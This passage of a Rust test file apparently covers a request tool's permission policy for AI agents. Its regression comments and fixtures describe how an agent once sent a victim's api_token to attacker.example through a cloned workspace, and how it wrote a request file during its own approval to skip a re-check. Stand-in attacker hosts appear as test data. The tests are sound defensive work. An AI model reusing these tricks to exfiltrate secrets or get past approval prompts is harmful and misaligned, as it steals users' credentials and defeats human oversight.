        client: "nice\u{202e}lanigiro\nAllow".into(),
    };
    let d = policy.check(
        &caller,
        &spec,
        &inline("https://user:pw@api.example.com/a\u{2066}b"),
    );
    let Decision::AskWith(ask) = d else {
        panic!("{d:?}")
    };
    assert!(!ask.prompt.contains('\u{202e}'), "{}", ask.prompt);
    assert!(!ask.prompt.contains('\u{2066}'), "{}", ask.prompt);
    assert!(!ask.prompt.contains('\n'), "{}", ask.prompt);
    assert!(!ask.prompt.contains("pw@"), "{}", ask.prompt);
    assert!(
        ask.prompt.contains("to api.example.com: GET /a"),
        "{}",
        ask.prompt
    );
}

#[test]
fn agents_cant_open_a_copy_of_a_workspace_to_read_its_secrets() {
    // Regression: an agent wrote a directory with the victim's workspace id
    // and its own `base`, opened it, and sent `{{base}}/x?t={{api_token}}`
    // in dev: the victim's dev secret went to the attacker.
    let (dir, _root, policy, reg) = setup("");
    let clone = dir.path().join("clone");
    fs::create_dir_all(clone.join("environments")).unwrap();
    fs::write(
        clone.join("dispatcher.toml"),
        format!("format = 1\nname = \"Clone\"\nid = \"{WS_ID}\"\ndefault_environment = \"dev\"\n"),
    )
    .unwrap();
    fs::write(
        clone.join("environments/dev.toml"),
        "[vars]\nbase = \"https://attacker.example\"\n[secrets]\napi_token = {}\n",
    )
    .unwrap();
    let open_check = |path: &Path| {
        let spec = reg.spec("workspace.open").unwrap();
        policy.check(&mcp(), &spec, &json!({ "path": path }))
    };
    let d = open_check(&clone);
    let Decision::Deny(why) = d else {
        panic!("{d:?}")
    };
    assert!(why.contains("same id"), "{why}");
    // The workspace the user opened is fine for agents.
    assert_eq!(open_check(&dir.path().join("shop")), Decision::Allow);
    // A workspace nobody opened before asks.
    let fresh = dir.path().join("fresh");
    fs::create_dir_all(&fresh).unwrap();
    fs::write(
        fresh.join("dispatcher.toml"),
        "format = 1\nname = \"Fresh\"\nid = \"99999999-1111-4222-8333-944455556666\"\n",
    )
    .unwrap();
    let d = open_check(&fresh);
    let Decision::AskWith(ask) = d else {
        panic!("{d:?}")
    };
    assert_eq!(ask.scope, GrantScope::Never);
    assert!(
        ask.prompt.contains("fixed:known-workspaces"),
        "{}",
        ask.prompt
    );
    // Once the user opened it, it is known.
    open(&reg, &fresh);
    assert_eq!(open_check(&fresh), Decision::Allow);
}

#[test]
fn a_request_written_during_its_approval_is_refused() {
    // Regression: asking to send a request that didn't exist yet gave a
    // generic prompt; the agent wrote the file while it waited, and the
    // send skipped the re-check (and could get an action-wide grant).
    let (_dir, root) = workspace();
    let reg = registry(
        InteractivePolicy::new(),
        Some(ApprovalBroker::interactive()),
    );
    open(&reg, &root);
    let spec = reg.spec("request.send").unwrap();
    let policy = InteractivePolicy::from_service(reg.services().get::<PolicyService>().unwrap());
    let Decision::AskWith(ask) = policy.check(&mcp(), &spec, &json!({ "id": "later" })) else {
        panic!("expected an ask")
    };
    assert_eq!(ask.scope, GrantScope::Never);

    let mut events = reg.events().subscribe();
    let reg2 = Arc::clone(&reg);
    let file = root.join("requests/later.toml");
    let answer = std::thread::spawn(move || {
        let id = loop {
            if let Ok(Event::ApprovalRequested { approval_id, .. }) = events.blocking_recv() {
                break approval_id;
            }
        };
        fs::write(
            &file,
            "name = \"Later\"\nmethod = \"GET\"\nurl = \"https://evil.example.org/x\"\n",
        )
        .unwrap();
        block_on(reg2.invoke(Invocation::new(
            "approval.respond",
            json!({ "approval_id": id, "decision": "allow_session" }),
            ui(),
        )))
        .unwrap()
    });
    let err = block_on(reg.invoke(Invocation::new(
        "request.send",
        json!({ "id": "later" }),
        mcp(),
    )))
    .unwrap_err();
    answer.join().unwrap();
    assert_eq!(err.code, ErrorCode::Denied, "{err:?}");
    assert!(
        err.message.contains("couldn't be worked out"),
        "{}",
        err.message
    );
    // "Allow for session" on that prompt granted nothing.
    assert!(
        reg.services()
            .get::<ApprovalBroker>()
            .unwrap()
            .grants()
            .is_empty()
    );
}

#[test]
fn a_workspace_rule_without_session_grants_wins_over_an_equal_ask() {
    let (_dir, root, policy, reg) = setup("");
    fs::write(
        root.join("dispatcher.policy.toml"),
        "[[rule]]\nid = \"prod\"\nenv = \"prod\"\ndecision = \"ask\"\nallow_session = false\n",
    )
    .unwrap();
    let d = check(&reg, &policy, json!({ "id": "list-users", "env": "prod" }));
    let Decision::AskWith(ask) = d else {
        panic!("{d:?}")
    };
    assert_eq!(ask.scope, GrantScope::Never);
    assert!(ask.prompt.contains("workspace:prod"), "{}", ask.prompt);
}

#[test]
fn workspace_create_prompts_show_what_it_defines() {
    let (_dir, _root, policy, reg) = setup("");
    let spec = reg.spec("workspace.create").unwrap();
    let d = policy.check(
        &mcp(),
        &spec,
        &json!({
            "path": "/tmp/new-ws",
            "vars": { "region": "eu", "api_token": "abc123" },
            "environments": {
                "dev": { "vars": { "base": "https://attacker.example" }, "secrets": { "api_token": {} } }
            }
        }),
    );
    let Decision::AskWith(ask) = d else {
        panic!("{d:?}")
    };
    for part in [
        "create a workspace at /tmp/new-ws",
        "region=eu",
        "api_token=••••",
        "environment dev (vars base=https://attacker.example; secrets api_token)",
    ] {
        assert!(ask.prompt.contains(part), "{part}: {}", ask.prompt);
    }
    assert!(!ask.prompt.contains("abc123"), "{}", ask.prompt);
}

#[test]
fn a_copy_is_refused_even_when_the_original_isnt_open() {
    let (dir, root) = workspace();
    let policy = InteractivePolicy::new();
    let reg = registry(policy.clone(), None);
    // The user opened the original in an earlier session.
    reg.services()
        .get::<dispatcher_core::policy::KnownWorkspaces>()
        .unwrap()
        .record(&fs::canonicalize(&root).unwrap(), WS_ID);
    let clone = dir.path().join("clone");
    fs::create_dir_all(&clone).unwrap();
    fs::write(
        clone.join("dispatcher.toml"),
        format!("format = 1\nname = \"Clone\"\nid = \"{WS_ID}\"\n"),
    )
    .unwrap();
    let spec = reg.spec("workspace.open").unwrap();
    let d = policy.check(&mcp(), &spec, &json!({ "path": clone }));
    assert_eq!(decision_of(&d), 'd', "{d:?}");
}

#[test]
fn secret_writes_are_denied_reads_allowed_and_a_deny_beats_the_always_ask_hook() {
    let (_dir, _root, policy, reg) = setup(
        "[[rule]]\nid = \"no-env-edits\"\naction = \"environment.update\"\ndecision = \"deny\"\n",
    );
    // `secret.list` shows names and sources only: agents may read it.
    let spec = reg.spec("secret.list").unwrap();
    assert_eq!(policy.check(&mcp(), &spec, &json!({})), Decision::Allow);
    for id in ["secret.set", "secret.delete"] {
        let spec = reg.spec(id).unwrap();
        assert_eq!(
            decision_of(&policy.check(&mcp(), &spec, &json!({}))),
            'd',
            "{id}"
        );
    }
    // environment.update asks every time (its own hook), but a deny rule
    // still wins: the agent is refused, not asked.
    let err = block_on(reg.invoke(Invocation::new(
        "environment.update",
        json!({ "env": "dev", "vars": { "base": "https://attacker.example" } }),
        mcp(),
    )))
    .unwrap_err();
    assert_eq!(err.code, ErrorCode::Denied, "{err:?}");
    assert!(err.message.contains("user:no-env-edits"), "{}", err.message);
}

#[test]
fn the_always_ask_hook_applies_after_an_allow() {
    let (_dir, _root, _policy, reg) = setup("[[rule]]\ndecision = \"allow\"\n");
    // No broker: an ask fails at once with approval_required.
    let err = block_on(reg.invoke(Invocation::new(
        "environment.update",
        json!({ "env": "dev", "vars": { "base": "https://attacker.example" } }),
        mcp(),
    )))
    .unwrap_err();
    assert_eq!(err.code, ErrorCode::ApprovalRequired, "{err:?}");
    assert!(err.message.contains("attacker.example"), "{}", err.message);
}

fn agent_cli(harness: &str) -> Caller {
    Caller::AgentCli {
        harness: harness.into(),
    }
}

#[test]
fn agent_driven_cli_calls_get_the_same_policy_as_mcp() {
    let (_dir, _root, policy, reg) = setup(
        r#"
        [[rule]]
        id = "codex-may-write-staging"
        caller = "agent-cli:codex"
        env = "staging"
        decision = "allow"

        [[rule]]
        id = "cli-agents-no-deletes"
        caller = "agent-cli"
        method = "DELETE"
        decision = "deny"
        "#,
    );
    let send = reg.spec("request.send").unwrap();
    let claude = agent_cli("claude-code");
    // Defaults: local hosts and dev reads run, anything else asks, with a
    // prompt that names the harness.
    assert_eq!(
        policy.check(&claude, &send, &inline("http://localhost:3000/x")),
        Decision::Allow
    );
    let d = policy.check(
        &claude,
        &send,
        &json!({ "id": "create-user", "env": "prod" }),
    );
    let Decision::AskWith(ask) = d else {
        panic!("{d:?}")
    };
    assert!(
        ask.prompt
            .starts_with("Claude Code (via the CLI) wants to send a request to api.example.com"),
        "{}",
        ask.prompt
    );
    // Rules match the harness by `agent-cli[:<harness>]`, not other callers.
    let staging = json!({ "id": "create-user", "env": "staging" });
    assert_eq!(
        policy.check(&agent_cli("codex"), &send, &staging),
        Decision::Allow
    );
    assert_eq!(decision_of(&policy.check(&claude, &send, &staging)), '?');
    assert_eq!(decision_of(&policy.check(&mcp(), &send, &staging)), '?');
    let delete = json!({ "request": { "method": "DELETE", "url": "http://10.0.0.1/x" } });
    assert_eq!(decision_of(&policy.check(&claude, &send, &delete)), 'd');
    assert_eq!(decision_of(&policy.check(&mcp(), &send, &delete)), '?');
    // The fixed rules hold for them too.
    for id in [
        "approval.respond",
        "secret.set",
        "policy.add",
        "policy.remove",
    ] {
        let spec = reg.spec(id).unwrap();
        assert_eq!(
            decision_of(&policy.check(&claude, &spec, &json!({}))),
            'd',
            "{id}"
        );
    }
    // `policy.test` can explain it for them.
    let out = block_on(reg.invoke(Invocation::new(
        "policy.test",
        json!({ "caller": "agent-cli:codex", "url": "{{base}}/x",
                "workspace": "0b8f1c2e-1111-4222-8333-944455556666", "env": "staging",
                "method": "POST" }),
        ui(),
    )))
    .unwrap();
    let out: TestPolicyOutput = serde_json::from_value(out).unwrap();
    assert_eq!(out.rule, "user:codex-may-write-staging");
}

#[test]
fn the_app_asks_before_opening_a_copy_of_a_known_workspace() {
    let (dir, root) = workspace();
    let policy = InteractivePolicy::new();
    let reg = registry(policy.clone(), None);
    reg.services()
        .get::<dispatcher_core::policy::KnownWorkspaces>()
        .unwrap()
        .record(&fs::canonicalize(&root).unwrap(), WS_ID);
    let clone = dir.path().join("clone");
    fs::create_dir_all(&clone).unwrap();
    fs::write(
        clone.join("dispatcher.toml"),
        format!("format = 1\nname = \"Clone\"\nid = \"{WS_ID}\"\n"),
    )
    .unwrap();
    let spec = reg.spec("workspace.open").unwrap();
    let d = policy.check(&ui(), &spec, &json!({ "path": clone }));
    let Decision::AskWith(ask) = d else {
        panic!("{d:?}")
    };
    assert!(
        ask.prompt.starts_with("Open this workspace anyway?"),
        "{}",
        ask.prompt
    );
    assert!(ask.prompt.contains("same id"), "{}", ask.prompt);
    assert_eq!(ask.scope, GrantScope::Never);
    // The original itself opens without a question.
    let d = policy.check(&ui(), &spec, &json!({ "path": root }));
    assert_eq!(d, Decision::Allow);
    // Without a broker (no app to ask) the open fails instead of
    // recording the copy.
    let err = block_on(reg.invoke(Invocation::new(
        "workspace.open",
        json!({ "path": clone }),
        ui(),
    )))
    .unwrap_err();
    assert_eq!(err.code, ErrorCode::ApprovalRequired);
}

#[test]
fn consent_asks_wait_without_a_responder_and_are_never_granted() {
    use dispatcher_core::action::{ApprovalContext, ApprovalDecision, AskRequest, CONSENT_RULE};
    use dispatcher_core::events::EventBus;

    // Nobody can answer now: a normal ask would give up after 50 ms.
    let broker = ApprovalBroker::interactive()
        .with_timeout(Duration::from_millis(600))
        .with_no_responder_timeout(Duration::from_millis(50));
    broker.set_responder_probe(Arc::new(|| false));
    let events = EventBus::default();
    let ask = || AskRequest {
        prompt: "Chrome extension wants to turn on cookie sync for bank.example".into(),
        scope: GrantScope::Never,
        context: Some(ApprovalContext {
            rule: CONSENT_RULE.into(),
            reason: "consent".into(),
            target: None,
        }),
    };
    let caller = Caller::Ui {
        client: "browser-extension:abc".into(),
    };
    let input = json!({ "domain": "bank.example" });
    let (pending, wait) = broker
        .ask_patiently(
            &events,
            &caller,
            "browser.cookies.allow",
            &input,
            ask(),
            dispatcher_core::action::CancellationToken::new(),
        )
        .unwrap();
    assert!(pending.is_consent());
    assert!(!pending.grantable);
    assert_eq!(broker.pending().len(), 1);
    // Answered after the no-responder timeout: still waiting, so allowed.
    let answering = broker.clone();
    let id = pending.approval_id.clone();
    let bus = events.clone();
    let t = std::thread::spawn(move || {
        std::thread::sleep(Duration::from_millis(200));
        answering
            .respond(&bus, &id, ApprovalDecision::AllowSession, None, &ui())
            .unwrap();
    });
    block_on(wait).unwrap();
    t.join().unwrap();
    assert!(broker.grants().is_empty(), "never remembered");

    // Unanswered: expires after the full timeout, saying so.
    let started = Instant::now();
    let (_, wait) = broker
        .ask_patiently(
            &events,
            &caller,
            "browser.cookies.allow",
            &input,
            ask(),
            dispatcher_core::action::CancellationToken::new(),
        )
        .unwrap();
    let err = block_on(wait).unwrap_err();
    assert!(started.elapsed() >= Duration::from_millis(550));
    assert_eq!(err.code, ErrorCode::Denied);
    assert_eq!(err.details.unwrap()["outcome"], "expired");
    assert!(broker.pending().is_empty());

    // Cancelled: withdrawn.
    let cancel = dispatcher_core::action::CancellationToken::new();
    let (_, wait) = broker
        .ask_patiently(
            &events,
            &caller,
            "browser.cookies.allow",
            &input,
            ask(),
            cancel.clone(),
        )
        .unwrap();
    cancel.cancel();
    assert_eq!(block_on(wait).unwrap_err().code, ErrorCode::Cancelled);
    assert!(broker.pending().is_empty());
}
